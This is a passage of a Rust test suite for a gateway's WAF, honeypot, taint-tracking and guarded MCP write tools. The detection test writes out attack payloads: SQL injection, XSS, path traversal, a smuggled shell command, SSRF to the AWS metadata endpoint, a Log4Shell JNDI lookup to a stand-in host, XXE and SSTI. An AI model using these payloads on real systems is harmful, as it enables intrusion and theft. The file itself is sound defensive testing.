//! Comprehensive tests & property invariants for built-in Fast-Path WAF, active deception/honeypot,
//! dual-scope TTL taint table, independent `SecurityPolicy` CRD, Rollout/SLO exemption,
//! L7 -> eBPF/XDP ban handoff, RGL `sec.*` APIs, and guarded CLI/MCP write workflows.

use crate::{
    defense::{
        DefenseAction, DefenseMode, DefensePolicy,
        cli::{self, CorpusSample, PatchOp, WriteGuard},
        deception::{BackendObjectRef, DecoyAction, DecoySpec, TarpitBudget},
        rules::{ALL_RULESETS, CustomRuleSpec, ExclusionSpec, Severity},
        taint::{TaintLevel, TaintScope, TaintTable},
    },
    gateway::{
        build::{self, History},
        controller::{Options, Resources},
        security_policy::SECURITY_POLICY_KIND,
    },
    runtime::Shared,
    script::{Compiler, RequestData, RequestHeaders, agent},
};
use kube::core::DynamicObject;
use serde_json::{Value, json};
use std::{
    collections::BTreeMap,
    net::IpAddr,
    sync::Arc,
    time::{Duration, Instant},
};

fn full_owasp_policy(mode: DefenseMode) -> DefensePolicy {
    let mut policy = DefensePolicy {
        mode,
        ..Default::default()
    };
    policy.waf.rulesets = ALL_RULESETS.iter().map(|s| (*s).to_owned()).collect();
    policy.waf.thresholds.forensic_mirror = 5;
    policy.waf.thresholds.honeypot = 10;
    policy.waf.thresholds.block = 20;
    policy.taint.scope = TaintScope::Gateway;
    policy.taint.trap_score = 10;
    policy.taint.ban_score = 25;
    policy.deception.honeypot_backend = Some("honeypot:8080".into());
    policy.deception.decoys.push(DecoySpec {
        name: "dot-env".into(),
        match_paths: vec!["/.env".into(), "/.git/config".into()],
        match_args: vec![],
        match_cookies: vec![],
        action: DecoyAction::DecoyAndTaint,
        taint_points: 15,
        status: 200,
        headers: BTreeMap::from([
            ("Content-Type".into(), "text/plain; charset=utf-8".into()),
            ("Server".into(), "Apache/2.4.49".into()),
        ]),
        body: "APP_ENV=production\nAWS_ACCESS_KEY_ID=AKIA_CANARY_001\n".into(),
        body_config_map_ref: None,
        canary_cookie: Some("rgnix_canary".into()),
        capture_credentials: false,
    });
    policy
}

fn make_req(
    client: &str,
    method: &str,
    path: &str,
    query: &str,
    headers: BTreeMap<String, String>,
    body: Option<&str>,
) -> RequestData {
    RequestData {
        method: method.into(),
        path: path.into(),
        query: query.into(),
        host: "api.example.test".into(),
        remote_addr: client.into(),
        scheme: "https".into(),
        headers: RequestHeaders::from(headers),
        body: body.map(|b| crate::body::BodyView {
            bytes: bytes::Bytes::copy_from_slice(b.as_bytes()),
            complete: true,
        }),
        ..Default::default()
    }
}

#[test]
fn owasp_top10_detection_and_zero_false_positives() {
    let mut policy = full_owasp_policy(DefenseMode::Enforce);
    policy.waf.exclusions.push(ExclusionSpec {
        path_prefix: Some("/api/v1/posts".into()),
        target: Some("json:/body_html".into()),
        rulesets: vec!["xss".into()],
        rule_ids: vec![],
        skip_body: false,
    });
    let compiled = policy.compile(Some("honeypot:8080".into()), None).unwrap();

    // 1. All 8 OWASP categories (including anti-evasion variants) must be detected.
    let attacks: Vec<(&str, RequestData, &str)> = vec![
        (
            "sqli-tautology",
            make_req(
                "203.0.113.1",
                "GET",
                "/api/users",
                "id=1'+OR+'1'='1",
                BTreeMap::new(),
                None,
            ),
            "sqli",
        ),
        (
            "sqli-comment-evasion",
            make_req(
                "203.0.113.2",
                "GET",
                "/api/users",
                "id=1/**/UN/**/ION/**/SE/**/LECT/**/username,password/**/FROM/**/users--",
                BTreeMap::new(),
                None,
            ),
            "sqli",
        ),
        (
            "xss-script",
            make_req(
                "203.0.113.3",
                "POST",
                "/api/comments",
                "",
                BTreeMap::from([("content-type".into(), "application/json".into())]),
                Some(r#"{"text":"hello <script>alert(1)</script>"}"#),
            ),
            "xss",
        ),
        (
            "xss-html-entity-evasion",
            make_req(
                "203.0.113.4",
                "GET",
                "/search",
                "q=%26lt%3Bimg+src%3Dx+onerror%3Dalert(1)%26gt%3B",
                BTreeMap::new(),
                None,
            ),
            "xss",
        ),
        (
            "lfi-double-encoded",
            make_req(
                "203.0.113.5",
                "GET",
                "/download",
                "file=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
                BTreeMap::new(),
                None,
            ),
            "path-traversal",
        ),
        (
            "rce-shell-chain",
            make_req(
                "203.0.113.6",
                "POST",
                "/api/ping",
                "",
                BTreeMap::from([("content-type".into(), "application/json".into())]),
                Some(r#"{"host":"8.8.8.8; /bin/sh -c whoami"}"#),
            ),
            "rce",
        ),
        (
            "ssrf-aws-imds",
            make_req(
                "203.0.113.7",
                "POST",
                "/api/webhook",
                "",
                BTreeMap::from([("content-type".into(), "application/json".into())]),
                Some(r#"{"url":"http://169.254.169.254/latest/meta-data/iam/"}"#),
            ),
            "ssrf",
        ),
        (
            "java-log4shell",
            make_req(
                "203.0.113.8",
                "GET",
                "/api/login",
                "",
                BTreeMap::from([("user-agent".into(), "${jndi:ldap://evil.test/a}".into())]),
                None,
            ),
            "java-rce",
        ),
        (
            "xxe-entity",
            make_req(
                "203.0.113.9",
                "POST",
                "/api/xml",
                "",
                BTreeMap::from([("content-type".into(), "application/xml".into())]),
                Some(r#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>"#),
            ),
            "xxe-ssti",
        ),
        (
            "ssti-jinja",
            make_req(
                "203.0.113.10",
                "GET",
                "/greet",
                "name={{''.__class__.__mro__[1].__subclasses__()}}",
                BTreeMap::new(),
                None,
            ),
            "xxe-ssti",
        ),
        (
            "scanner-sqlmap",
            make_req(
                "203.0.113.11",
                "GET",
                "/api/health",
                "",
                BTreeMap::from([("user-agent".into(), "sqlmap/1.8#stable".into())]),
                None,
            ),
            "scanner",
        ),
    ];

    for (label, req, expected_tag) in attacks {
        let taint = TaintTable::new(64);
        let v = crate::defense::evaluate(&compiled, "r1", &req, None, &taint, Instant::now());
        assert!(
            v.tags.contains(expected_tag),
            "attack {label} missed expected tag {expected_tag}; got tags={:?}, hits={:?}",
            v.tags,
            v.hits
        );
        assert_ne!(
            v.effective_action,
            DefenseAction::Allow,
            "attack {label} was unexpectedly allowed"
        );
    }

    // 2. Normal traffic corpus (including excluded rich-text HTML field) must have 0 false positives.
    let benign = [
        make_req(
            "198.51.100.1",
            "GET",
            "/api/v1/orders",
            "page=2&limit=50&sort=created_at",
            BTreeMap::from([(
                "user-agent".into(),
                "Mozilla/5.0 (Macintosh; Intel Mac OS X)".into(),
            )]),
            None,
        ),
        make_req(
            "198.51.100.2",
            "POST",
            "/api/v1/notes",
            "",
            BTreeMap::from([("content-type".into(), "application/json".into())]),
            Some(
                r#"{"author":"O'Reilly","note":"Please select an item and update the order quantity to 3"}"#,
            ),
        ),
        make_req(
            "198.51.100.3",
            "POST",
            "/api/v1/cn",
            "",
            BTreeMap::from([("content-type".into(), "application/json".into())]),
            Some(
                r#"{"title":"2026年网关性能测试报告","summary":"吞吐量提升 30%，支持高并发查询"}"#,
            ),
        ),
        // Excluded rich-text field should not trigger XSS false positive.
        make_req(
            "198.51.100.4",
            "POST",
            "/api/v1/posts",
            "",
            BTreeMap::from([("content-type".into(), "application/json".into())]),
            Some(r#"{"title":"My Post","body_html":"<img src=\"x\" onerror=\"demo()\">"}"#),
        ),
    ];

    for (i, req) in benign.iter().enumerate() {
        let taint = TaintTable::new(64);
        let v = crate::defense::evaluate(&compiled, "r1", req, None, &taint, Instant::now());
        assert_eq!(
            v.effective_action,
            DefenseAction::Allow,
            "benign request #{i} triggered false positive: score={}, hits={:?}",
            v.effective_score,
            v.hits
        );
    }
}

#[test]
fn redos_adversarial_64k_payloads_stay_strictly_linear_time() {
    let policy = full_owasp_policy(DefenseMode::Enforce);
    let compiled = policy.compile(Some("honeypot:8080".into()), None).unwrap();
    let taint = TaintTable::new(64);

    let adversarial = [
        format!("'{}", "a".repeat(64 * 1024)),
        format!("{}{}", "(".repeat(16 * 1024), ")".repeat(16 * 1024)),
        "%25".repeat(20 * 1024),
        format!("{{{{{}", "a".repeat(60 * 1024)),
        "/*comment*/".repeat(5000),
    ];

    for (idx, payload) in adversarial.iter().enumerate() {
        let req = make_req(
            "203.0.113.99",
            "POST",
            "/api/submit",
            "",
            BTreeMap::from([("content-type".into(), "text/plain".into())]),
            Some(payload),
        );
        let started = Instant::now();
        let _ = crate::defense::evaluate(&compiled, "redos-route", &req, None, &taint, started);
        let elapsed = started.elapsed();
        assert!(
            elapsed < Duration::from_millis(50),
            "adversarial payload #{idx} took {:?}, violating linear-time bound",
            elapsed
        );
    }
}

#[test]
fn dual_scope_taint_gateway_shared_vs_route_isolated_and_decoy_trap() {
    let taint = TaintTable::new(256);
    let now = Instant::now();

    // Gateway-scoped routes A and B share taint.
    let gw_policy = full_owasp_policy(DefenseMode::Enforce);
    let compiled_gw = gw_policy
        .compile(Some("honeypot:8080".into()), None)
        .unwrap();

    // Attacker probes `/.env` on Route A.
    let probe = make_req("203.0.113.77", "GET", "/.env", "", BTreeMap::new(), None);
    let v1 = crate::defense::evaluate(&compiled_gw, "route-a", &probe, None, &taint, now);
    assert_eq!(v1.effective_action, DefenseAction::Decoy);
    assert_eq!(v1.decoy_name.as_deref(), Some("dot-env"));
    assert_eq!(v1.taint_level, TaintLevel::Trapped);
    assert!(
        v1.decoy_reply
            .as_ref()
            .unwrap()
            .headers
            .iter()
            .any(|(k, v, _)| k == "set-cookie" && v.contains("rgnix_canary=cnry_"))
    );

    // Same attacker sends a completely clean request to Route B -> automatically diverted to Honeypot!
    let clean_b = make_req(
        "203.0.113.77",
        "GET",
        "/api/v1/account",
        "",
        BTreeMap::new(),
        None,
    );
    let v2 = crate::defense::evaluate(&compiled_gw, "route-b", &clean_b, None, &taint, now);
    assert!(v2.was_trapped);
    assert_eq!(v2.effective_action, DefenseAction::Honeypot);

    // Route-isolated policy on Route C (inheritGatewayTaint=false) does NOT trap 203.0.113.77.
    let mut iso_policy = full_owasp_policy(DefenseMode::Enforce);
    iso_policy.taint.scope = TaintScope::Route;
    iso_policy.taint.inherit_gateway_taint = false;
    let compiled_iso = iso_policy
        .compile(Some("honeypot:8080".into()), None)
        .unwrap();

    let v3 = crate::defense::evaluate(&compiled_iso, "route-c", &clean_b, None, &taint, now);
    assert!(!v3.was_trapped);
    assert_eq!(v3.effective_action, DefenseAction::Allow);

    // Different attacker hits decoy on isolated Route C -> trapped on Route C ONLY, NOT Route A!
    let probe_c = make_req("198.51.100.88", "GET", "/.env", "", BTreeMap::new(), None);
    let v4 = crate::defense::evaluate(&compiled_iso, "route-c", &probe_c, None, &taint, now);
    assert_eq!(v4.effective_action, DefenseAction::Decoy);
    let clean_c_same_ip = make_req(
        "198.51.100.88",
        "GET",
        "/api/items",
        "",
        BTreeMap::new(),
        None,
    );
    let v5 = crate::defense::evaluate(
        &compiled_iso,
        "route-c",
        &clean_c_same_ip,
        None,
        &taint,
        now,
    );
    assert_eq!(v5.effective_action, DefenseAction::Honeypot);
    let v6 = crate::defense::evaluate(&compiled_gw, "route-a", &clean_c_same_ip, None, &taint, now);
    assert_eq!(v6.effective_action, DefenseAction::Allow);
}

#[test]
fn tarpit_budget_enforces_per_ip_and_global_caps_cleanly() {
    let budget = TarpitBudget::new(3);
    let ip1: IpAddr = "203.0.113.10".parse().unwrap();
    let ip2: IpAddr = "203.0.113.11".parse().unwrap();

    let p1 = budget.try_acquire(ip1, 2).expect("first ip1");
    let p2 = budget.try_acquire(ip1, 2).expect("second ip1");
    // Per-IP cap of 2 blocks third ip1 attempt.
    assert!(budget.try_acquire(ip1, 2).is_none());
    // Different IP can still claim the 3rd global slot.
    let p3 = budget.try_acquire(ip2, 2).expect("first ip2");
    assert_eq!(budget.active_count(), 3);
    // Global cap of 3 now exhausted.
    assert!(budget.try_acquire(ip2, 2).is_none());

    drop(p1);
    drop(p2);
    drop(p3);
    assert_eq!(budget.active_count(), 0);
    assert!(budget.try_acquire(ip1, 2).is_some());
}

#[tokio::test]
async fn xdp_ban_handoff_receives_ban_only_in_enforce_gateway_scope() {
    let dir = tempfile::tempdir().unwrap();
    let sock_path = dir.path().join("xdp-ban.sock");
    let listener = tokio::net::UnixListener::bind(&sock_path).unwrap();

    let (received_tx, received_rx) = tokio::sync::oneshot::channel::<String>();
    tokio::spawn(async move {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut buf = vec![0u8; 2048];
            let n = stream.read(&mut buf).await.unwrap_or(0);
            let _ = stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}")
                .await;
            let _ = received_tx.send(String::from_utf8_lossy(&buf[..n]).into_owned());
        }
    });

    let (ban_client, rx, path) = crate::xdp::handoff::BanClient::spawn(Some(sock_path));
    tokio::spawn(crate::xdp::handoff::BanClient::run_dispatcher(
        path.unwrap(),
        rx.unwrap(),
    ));

    let mut policy = full_owasp_policy(DefenseMode::Observe);
    policy.taint.xdp_ban.enabled = true;
    policy.taint.ban_score = 10;
    let compiled_obs = policy.compile(None, None).unwrap();
    let taint = TaintTable::new(64);

    // Observe mode must NEVER emit an XDP ban.
    let sqli_req = make_req(
        "203.0.113.55",
        "GET",
        "/api/users",
        "id=1'+UNION+SELECT+1,2,3--",
        BTreeMap::new(),
        None,
    );
    let v_obs =
        crate::defense::evaluate(&compiled_obs, "r1", &sqli_req, None, &taint, Instant::now());
    assert!(!v_obs.should_emit_xdp_ban);
    assert_eq!(v_obs.effective_action, DefenseAction::Observe);

    // Enforce mode in Gateway scope DOES emit XDP ban.
    policy.mode = DefenseMode::Enforce;
    let compiled_enf = policy.compile(None, None).unwrap();
    let v_enf =
        crate::defense::evaluate(&compiled_enf, "r1", &sqli_req, None, &taint, Instant::now());
    assert!(v_enf.should_emit_xdp_ban);
    ban_client.ban_ip(
        "203.0.113.55".parse().unwrap(),
        compiled_enf.xdp_ban_ttl.as_secs(),
        v_enf.xdp_ban_reason.as_deref().unwrap(),
    );

    let payload = tokio::time::timeout(Duration::from_secs(2), received_rx)
        .await
        .expect("xdp ban arrived in time")
        .unwrap();
    assert!(payload.contains("POST /v1/bans"));
    assert!(payload.contains("203.0.113.55/32"));
}

#[test]
fn independent_security_policy_crd_gateway_lock_and_reference_grant() {
    fn dyn_obj(val: Value) -> Arc<DynamicObject> {
        Arc::new(serde_json::from_value(val).unwrap())
    }

    let options = Options {
        namespace: "edge".into(),
        name: "main".into(),
        namespaces: vec![],
        publish_namespace: "edge".into(),
        publish_service: "edge".into(),
        identity: "pod-1".into(),
        http_port: 80,
        https_port: 443,
        identity_policy: Default::default(),
        cache_zone: None,
        upload_temp_dir: None,
        artifact_policy: Default::default(),
    };

    let mut base_resources = Resources::new();
    base_resources.insert(
        "GatewayClass".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1",
            "kind": "GatewayClass",
            "metadata": {"name": "edge"},
            "spec": {"controllerName": crate::gateway::CONTROLLER}
        }))],
    );
    base_resources.insert(
        "Gateway".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1",
            "kind": "Gateway",
            "metadata": {"name": "main", "namespace": "edge", "uid": "gw-1"},
            "spec": {
                "gatewayClassName": "edge",
                "listeners": [{"name": "http", "protocol": "HTTP", "port": 80, "allowedRoutes": {"namespaces": {"from": "All"}}}]
            }
        }))],
    );
    base_resources.insert(
        "HTTPRoute".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1",
            "kind": "HTTPRoute",
            "metadata": {"name": "api", "namespace": "prod", "uid": "rt-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
            "spec": {
                "parentRefs": [{"name": "main", "namespace": "edge"}],
                "hostnames": ["api.example.test"],
                "rules": [{"backendRefs": [{"name": "app", "port": 8080}]}]
            }
        }))],
    );
    base_resources.insert(
        "Service".into(),
        vec![
            dyn_obj(json!({
                "apiVersion": "v1", "kind": "Service",
                "metadata": {"name": "app", "namespace": "prod"},
                "spec": {"ports": [{"port": 8080, "protocol": "TCP"}]}
            })),
            dyn_obj(json!({
                "apiVersion": "v1", "kind": "Service",
                "metadata": {"name": "web-honeypot", "namespace": "sec-honeypot"},
                "spec": {"ports": [{"port": 8080, "protocol": "TCP"}]}
            })),
        ],
    );
    base_resources.insert(
        "EndpointSlice".into(),
        vec![
            dyn_obj(json!({
                "apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice",
                "metadata": {"name": "app-1", "namespace": "prod", "labels": {"kubernetes.io/service-name": "app"}},
                "addressType": "IPv4",
                "ports": [{"port": 8080, "protocol": "TCP"}],
                "endpoints": [{"addresses": ["10.1.0.10"], "conditions": {"ready": true}}]
            })),
            dyn_obj(json!({
                "apiVersion": "discovery.k8s.io/v1", "kind": "EndpointSlice",
                "metadata": {"name": "hp-1", "namespace": "sec-honeypot", "labels": {"kubernetes.io/service-name": "web-honeypot"}},
                "addressType": "IPv4",
                "ports": [{"port": 8080, "protocol": "TCP"}],
                "endpoints": [{"addresses": ["10.99.0.5"], "conditions": {"ready": true}}]
            })),
        ],
    );

    // Case 1: Cross-namespace honeypotBackendRef WITHOUT ReferenceGrant -> RefNotPermitted & fail-closed.
    let mut res_no_grant = base_resources.clone();
    res_no_grant.insert(
        SECURITY_POLICY_KIND.into(),
        vec![dyn_obj(json!({
            "apiVersion": "rgnix.io/v1beta1",
            "kind": "SecurityPolicy",
            "metadata": {"name": "gw-sec", "namespace": "edge", "uid": "sp-1", "creationTimestamp": "2026-12-01T00:00:00Z"},
            "spec": {
                "targetRefs": [{"kind": "Gateway", "name": "main"}],
                "mode": "enforce",
                "locked": true,
                "waf": {"rulesets": ["sqli", "xss"]},
                "deception": {
                    "honeypotBackendRef": {"name": "web-honeypot", "namespace": "sec-honeypot", "port": 8080}
                }
            }
        }))],
    );
    let gw_listener = crate::model::Listener {
        address: "0.0.0.0:8080".parse().unwrap(),
        tls: false,
        http2: false,
        proxy_protocol: false,
        proxy_trusted: vec![],
        tls_policy: Default::default(),
    };
    let shared = Shared::for_test(crate::model::RuntimeSnapshot::empty(vec![gw_listener]));
    let (built_no_grant, _) = build::build(&res_no_grant, &options, &shared, History::default());
    let sp_status = built_no_grant
        .updates
        .iter()
        .find(|u| u.kind == SECURITY_POLICY_KIND)
        .expect("SecurityPolicy status update");
    assert_eq!(
        sp_status.status["ancestors"][0]["conditions"][0]["reason"],
        "RefNotPermitted"
    );

    // Case 2: Add ReferenceGrant from rgnix.io/SecurityPolicy -> accepted!
    // Also add a Route SecurityPolicy trying to downgrade locked mode to `observe` -> PolicyLocked!
    let mut res_locked = res_no_grant.clone();
    res_locked.insert(
        "ReferenceGrant".into(),
        vec![dyn_obj(json!({
            "apiVersion": "gateway.networking.k8s.io/v1beta1",
            "kind": "ReferenceGrant",
            "metadata": {"name": "allow-secpol", "namespace": "sec-honeypot"},
            "spec": {
                "from": [{"group": "rgnix.io", "kind": "SecurityPolicy", "namespace": "edge"}],
                "to": [{"group": "", "kind": "Service", "name": "web-honeypot"}]
            }
        }))],
    );
    res_locked.upsert(
        SECURITY_POLICY_KIND,
        dyn_obj(json!({
            "apiVersion": "rgnix.io/v1beta1",
            "kind": "SecurityPolicy",
            "metadata": {"name": "route-downgrade", "namespace": "prod", "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
            "spec": {
                "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                "mode": "observe"
            }
        })),
    );
    let (built_locked, _) = build::build(&res_locked, &options, &shared, History::default());
    let gw_sp = built_locked
        .updates
        .iter()
        .find(|u| {
            u.kind == SECURITY_POLICY_KIND && u.object.metadata.name.as_deref() == Some("gw-sec")
        })
        .unwrap();
    assert_eq!(
        gw_sp.status["ancestors"][0]["conditions"][0]["status"],
        "True"
    );
    assert!(gw_sp.status["observedDefenseDigest"].is_string());

    let rt_sp = built_locked
        .updates
        .iter()
        .find(|u| {
            u.kind == SECURITY_POLICY_KIND
                && u.object.metadata.name.as_deref() == Some("route-downgrade")
        })
        .unwrap();
    assert_eq!(
        rt_sp.status["ancestors"][0]["conditions"][0]["status"],
        "False"
    );
    assert_eq!(
        rt_sp.status["ancestors"][0]["conditions"][0]["reason"],
        "PolicyLocked"
    );

    // Case 3: Valid Route SecurityPolicy with single-route taint isolation + cross-ns Gateway honeypot inherited!
    let mut res_ok = res_locked.clone();
    res_ok.upsert(
        SECURITY_POLICY_KIND,
        dyn_obj(json!({
            "apiVersion": "rgnix.io/v1beta1",
            "kind": "SecurityPolicy",
            "metadata": {"name": "route-downgrade", "namespace": "prod", "uid": "sp-2", "creationTimestamp": "2026-12-02T00:00:00Z"},
            "spec": {
                "targetRefs": [{"kind": "HTTPRoute", "name": "api"}],
                "mode": "enforce",
                "taint": {"scope": "route", "inheritGatewayTaint": false}
            }
        })),
    );
    let (built_ok, _) = build::build(&res_ok, &options, &shared, History::default());
    assert!(
        built_ok
            .snapshot
            .backends
            .contains_key("defense:sec-honeypot/web-honeypot:8080")
    );
    let route = &built_ok.snapshot.hosts[0].routes[0];
    let def = route
        .settings
        .defense
        .as_ref()
        .expect("compiled defense attached to route");
    assert_eq!(def.policy.mode, DefenseMode::Enforce);
    assert_eq!(def.policy.taint.scope, TaintScope::Route);
    assert!(def.enabled_rulesets.contains("sqli"));
    assert_eq!(
        def.honeypot_backend_key.as_deref(),
        Some("defense:sec-honeypot/web-honeypot:8080")
    );
}

#[test]
fn mcp_and_cli_defense_write_guardrails_cas_patch_and_rollback() {
    // 1. Default MCP (read-only) must NOT advertise write tools and must reject write calls.
    let list_ro =
        agent::handle_mcp_message(&json!({"jsonrpc": "2.0", "id": 1, "method": "tools/list"}))
            .unwrap();
    let names_ro: Vec<&str> = list_ro["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(names_ro.contains(&"rgnix_defense_inspect"));
    assert!(names_ro.contains(&"rgnix_defense_verify"));
    assert!(names_ro.contains(&"rgnix_defense_wait"));
    assert!(!names_ro.contains(&"rgnix_defense_apply"));
    assert!(!names_ro.contains(&"rgnix_defense_patch"));
    assert!(!names_ro.contains(&"rgnix_defense_rollback"));

    let call_ro = agent::handle_mcp_message(&json!({
        "jsonrpc": "2.0", "id": 2, "method": "tools/call",
        "params": {
            "name": "rgnix_defense_apply",
            "arguments": {"target_file": "/tmp/evil.json", "spec": {}, "reason": "test"}
        }
    }))
    .unwrap();
    assert_eq!(call_ro["result"]["isError"], true);
    assert!(
        call_ro["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("DEFENSE_WRITE_DISABLED")
    );

    // 2. Opt-in MCP write guard with strict file allowlist & history dir.
    let dir = tempfile::tempdir().unwrap();
    let allowed_file = dir.path().join("defense.json");
    let forbidden_file = dir.path().join("other.json");
    let hist_dir = dir.path().join("history");

    let guard = WriteGuard {
        enabled: true,
        enforce_namespace_allowlist: true,
        allowed_namespaces: vec!["prod".into()],
        allow_gateway_policy: false,
        allow_downgrade: false,
        enforce_file_allowlist: true,
        allowed_files: vec![allowed_file.clone()],
        history_dir: Some(hist_dir.clone()),
    };

    let list_rw = agent::handle_mcp_message_with_guard(
        &json!({"jsonrpc": "2.0", "id": 3, "method": "tools/list"}),
        &guard,
    )
    .unwrap();
    let names_rw: Vec<&str> = list_rw["result"]["tools"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert!(names_rw.contains(&"rgnix_defense_apply"));
    assert!(names_rw.contains(&"rgnix_defense_patch"));
    assert!(names_rw.contains(&"rgnix_defense_rollback"));

    // Writing outside allowlist must fail.
    let err_outside = agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": 4, "method": "tools/call",
            "params": {
                "name": "rgnix_defense_apply",
                "arguments": {
                    "target_file": forbidden_file.to_str().unwrap(),
                    "spec": full_owasp_policy(DefenseMode::Enforce),
                    "reason": "test-outside"
                }
            }
        }),
        &guard,
    )
    .unwrap();
    assert_eq!(err_outside["result"]["isError"], true);
    assert!(
        err_outside["result"]["content"][0]["text"]
            .as_str()
            .unwrap()
            .contains("DEFENSE_FILE_FORBIDDEN")
    );

    // Dry-run apply to allowed file leaves file uncreated.
    let dry = agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": 5, "method": "tools/call",
            "params": {
                "name": "rgnix_defense_apply",
                "arguments": {
                    "target_file": allowed_file.to_str().unwrap(),
                    "spec": full_owasp_policy(DefenseMode::Enforce),
                    "reason": "dry-run-init",
                    "dry_run": true
                }
            }
        }),
        &guard,
    )
    .unwrap();
    assert_eq!(dry["result"]["isError"], false);
    assert!(!allowed_file.exists());

    // Real apply commits atomically.
    let applied = agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": 6, "method": "tools/call",
            "params": {
                "name": "rgnix_defense_apply",
                "arguments": {
                    "target_file": allowed_file.to_str().unwrap(),
                    "spec": full_owasp_policy(DefenseMode::Enforce),
                    "reason": "initial-baseline"
                }
            }
        }),
        &guard,
    )
    .unwrap();
    assert_eq!(applied["result"]["isError"], false);
    let apply_body: Value =
        serde_json::from_str(applied["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    let sha_v1 = apply_body["new_sha256"].as_str().unwrap().to_owned();
    assert!(allowed_file.exists());

    // Wrong CAS expected_sha256 rejected.
    let conflict = cli::patch_file(
        &allowed_file,
        &[PatchOp::SetTaint {
            enabled: None,
            scope: Some(TaintScope::Route),
            inherit_gateway_taint: None,
            ttl: None,
            trap_score: None,
            ban_score: None,
            xdp_ban_enabled: None,
            xdp_ban_ttl: None,
        }],
        &guard,
        Some("0000000000000000000000000000000000000000000000000000000000000000"),
        false,
        false,
        None,
    );
    assert!(
        conflict
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_CONFLICT_RETRY")
    );

    // Downgrade enforce -> observe rejected when guard.allow_downgrade=false.
    let downgrade = cli::patch_file(
        &allowed_file,
        &[PatchOp::SetMode {
            mode: DefenseMode::Observe,
        }],
        &guard,
        Some(&sha_v1),
        false,
        true,
        None,
    );
    assert!(
        downgrade
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_DOWNGRADE_FORBIDDEN")
    );

    // Hot-patch a 0-day custom virtual-patch rule via MCP `rgnix_defense_patch` with valid CAS.
    let patched = agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": 7, "method": "tools/call",
            "params": {
                "name": "rgnix_defense_patch",
                "arguments": {
                    "target_file": allowed_file.to_str().unwrap(),
                    "expected_sha256": sha_v1,
                    "reason": "hotfix-cve-2026-9999",
                    "ops": [
                        {
                            "op": "upsert_rule",
                            "rule": CustomRuleSpec {
                                id: "cve-2026-9999".into(),
                                targets: vec!["path".into(), "query".into()],
                                pattern: "evil_zero_day_gadget".into(),
                                score: 25,
                                severity: Severity::Critical,
                                case_insensitive: true,
                                action: Some("block".into()),
                            }
                        },
                        {
                            "op": "set_taint",
                            "scope": "route"
                        }
                    ]
                }
            }
        }),
        &guard,
    )
    .unwrap();
    assert_eq!(patched["result"]["isError"], false);
    let patch_body: Value =
        serde_json::from_str(patched["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    let sha_v2 = patch_body["new_sha256"].as_str().unwrap().to_owned();
    assert_ne!(sha_v1, sha_v2);

    // Verify new rule catches 0-day attack via `rgnix_defense_verify`.
    let verified = agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": 8, "method": "tools/call",
            "params": {
                "name": "rgnix_defense_verify",
                "arguments": {
                    "file_path": allowed_file.to_str().unwrap(),
                    "corpus": [CorpusSample {
                        name: "clean-health".into(),
                        method: "GET".into(),
                        host: "api.example.test".into(),
                        path: "/healthz".into(),
                        headers: BTreeMap::new(),
                        client: "198.51.100.1".into(),
                        body: String::new(),
                    }],
                    "attacks": [CorpusSample {
                        name: "zero-day".into(),
                        method: "GET".into(),
                        host: "api.example.test".into(),
                        path: "/api/run?x=EVIL_ZERO_DAY_GADGET".into(),
                        headers: BTreeMap::new(),
                        client: "203.0.113.50".into(),
                        body: String::new(),
                    }]
                }
            }
        }),
        &guard,
    )
    .unwrap();
    assert_eq!(verified["result"]["isError"], false);

    // Rollback restores exact v1 sha256!
    let rolled = agent::handle_mcp_message_with_guard(
        &json!({
            "jsonrpc": "2.0", "id": 9, "method": "tools/call",
            "params": {
                "name": "rgnix_defense_rollback",
                "arguments": {
                    "target_file": allowed_file.to_str().unwrap(),
                    "reason": "revert-test"
                }
            }
        }),
        &guard,
    )
    .unwrap();
    assert_eq!(rolled["result"]["isError"], false);
    let rb_body: Value =
        serde_json::from_str(rolled["result"]["content"][0]["text"].as_str().unwrap()).unwrap();
    assert_eq!(rb_body["new_sha256"], sha_v1);

    // Verify K8s WriteGuard rejects non-allowlisted namespace & Gateway policy cleanly.
    assert!(
        guard
            .check_k8s_target("other-ns", "HTTPRoute")
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_NAMESPACE_FORBIDDEN")
    );
    assert!(
        guard
            .check_k8s_target("prod", "Gateway")
            .unwrap_err()
            .to_string()
            .contains("DEFENSE_GATEWAY_POLICY_FORBIDDEN")
    );
    assert!(guard.check_k8s_target("prod", "HTTPRoute").is_ok());
}

#[test]
fn rgl_sec_builtins_and_reply_with_work_end_to_end() {
    let compiler = Compiler::new().unwrap();
    let src = r#"
function on_request()
    if sec.is_trapped() or sec.waf_score() >= 5 or sec.has_tag("scanner") then
        return resp.reply_with(200, "application/json", "{\"trap\":true}")
    end
    return route.pass()
end
"#;
    let compiled = compiler.from_bytes(src.as_bytes(), false).unwrap();

    let mut clean_req = make_req("198.51.100.1", "GET", "/api", "", BTreeMap::new(), None);
    let (_, out_clean) = compiled
        .request_with_config(Arc::new(clean_req.clone()), None)
